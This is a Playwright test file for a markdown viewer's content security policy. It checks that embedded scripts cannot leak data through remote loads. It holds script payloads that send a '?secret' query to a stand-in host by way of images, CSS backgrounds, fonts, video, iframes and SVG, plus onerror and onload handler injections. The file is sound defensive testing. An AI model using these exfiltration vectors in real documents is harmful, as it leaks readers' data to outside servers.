// SPDX-License-Identifier: Apache-2.0
// What a document can load from elsewhere (MH-11, amendment A1, ADR-0044): remote pictures only while
// no script runs, everything once the user allows network, nothing while the document is not trusted.
// EgressTests.swift asks the app's own web view the same questions.
import { expect, type Page, test } from '@playwright/test';

const REMOTE = 'https://example.com';
const SVG = '<svg xmlns="http://www.w3.org/2000/svg" width="9" height="9"/>';

/** Opens `text` as a document and collects what it asks for on the remote host. */
async function open(page: Page, text: string, query = ''): Promise<string[]> {
  const asked: string[] = [];
  await page.route(`${REMOTE}/**`, (route) => {
    asked.push(new URL(route.request().url()).pathname);
    return route.fulfill({ contentType: 'image/svg+xml', body: SVG });
  });
  await page.goto(`/__fixtures/view/text.md?text=${encodeURIComponent(text)}${query}`);
  await page.waitForFunction(() => typeof window.inlayReadView?.stats?.renderMs === 'number');
  return asked;
}

/** Every way a script has to make the page load something, each with a name of its own. */
const TRIES = `
  const at = (name) => '${REMOTE}/' + name + '?secret';
  new Image().src = at('image');
  const add = (tag, set, to = document.body) => { const e = document.createElement(tag); set(e); to.append(e); return e; };
  add('div', (e) => { e.style.cssText = 'width:9px;height:9px;background:url(' + at('css') + ')'; });
  add('video', (e) => { e.src = at('video'); e.poster = at('poster'); e.load(); });
  add('audio', (e) => { e.src = at('audio'); e.load(); });
  add('link', (e) => { e.rel = 'icon'; e.href = at('icon'); }, document.head);
  add('link', (e) => { e.rel = 'preload'; e.as = 'image'; e.href = at('preload'); }, document.head);
  new FontFace('f', 'url(' + at('font') + ')').load().catch(() => {});
  document.body.insertAdjacentHTML('beforeend', '<svg><image href="' + at('svg') + '" width="9" height="9"/></svg><picture><source srcset="' + at('srcset') + '"><img alt=""></picture>');
  const frame = add('iframe', () => {});
  try { new frame.contentWindow.Image().src = at('frame-image'); frame.contentDocument.body.innerHTML = '<img src="' + at('frame') + '">'; } catch {}
  document.documentElement.dataset.tried = 'yes';
`;

test('a script cannot send anything out in the address of a picture, a font or a video', async ({
  page,
}) => {
  test.fail(true, 'S1: img-src allows every https address');
  const asked = await open(page, `![](${REMOTE}/static)\n\n<script>${TRIES}</script>\n`);
  await expect(page.locator('html')).toHaveAttribute('data-tried', 'yes');
  await page.waitForTimeout(800);
  expect(asked).toEqual([]);
});

test('nor when it writes the page again', async ({ page }) => {
  test.fail(true, 'S1');
  const asked = await open(
    page,
    `<script>addEventListener('load', () => setTimeout(() => { document.open(); document.write('<html data-again="yes"><body><img src="${REMOTE}/again?secret"></body></html>'); document.close(); }, 300));</script>\n`,
  );
  await expect(page.locator('html')).toHaveAttribute('data-again', 'yes');
  await page.waitForTimeout(500);
  expect(asked).toEqual([]);
});

for (const [name, text] of [
  ['an event handler', `<img src="data:," onerror="new Image().src='${REMOTE}/handler'">`],
  ['a handler on an SVG', `<svg onload="new Image().src='${REMOTE}/handler'"></svg>`],
]) {
  test(`${name} is a script as well`, async ({ page }) => {
    test.fail(true, 'S1');
    const asked = await open(page, `${text}\n\n![](${REMOTE}/static)\n`);
    await page.waitForTimeout(500);
    expect(asked).toEqual([]);
  });
}

test('a document without scripts keeps its remote pictures and videos, and nothing can run in it', async ({
  page,
}) => {
  test.fail(true, 'A1: media is refused everywhere, and scripts are allowed everywhere');
  const asked = await open(
    page,
    `# Badges\n\n![badge](${REMOTE}/badge)\n\n<video src="${REMOTE}/video"></video>\n\nText that says \`<script>\` and onclick= is no script.\n\n\`\`\`html\n<script>1</script>\n\`\`\`\n`,
  );
  await expect.poll(() => asked).toEqual(expect.arrayContaining(['/badge', '/video']));
  // The two never come together: were a script overlooked, the policy would still stop it.
  const ran = await page.evaluate(() => {
    const el = document.createElement('script');
    el.textContent = 'document.documentElement.dataset.ran = "yes"';
    document.body.append(el);
    return document.documentElement.dataset.ran ?? 'no';
  });
  expect(ran).toBe('no');
});

test('a document that is not trusted loads nothing from elsewhere', async ({ page }) => {
  test.fail(true, 'S12: opening it tells the remote server');
  const asked = await open(page, `![](${REMOTE}/static)\n`, '&quarantined=1');
  await page.waitForTimeout(500);
  expect(asked).toEqual([]);
});

test('with network allowed a document with scripts loads pictures and videos', async ({ page }) => {
  test.fail(true, 'media is refused even then');
  const asked = await open(
    page,
    `![](${REMOTE}/static)\n\n<video src="${REMOTE}/video"></video>\n\n<script>new Image().src = '${REMOTE}/image'</script>\n`,
    '&allowNetwork=1',
  );
  await expect.poll(() => asked).toEqual(expect.arrayContaining(['/static', '/image', '/video']));
});
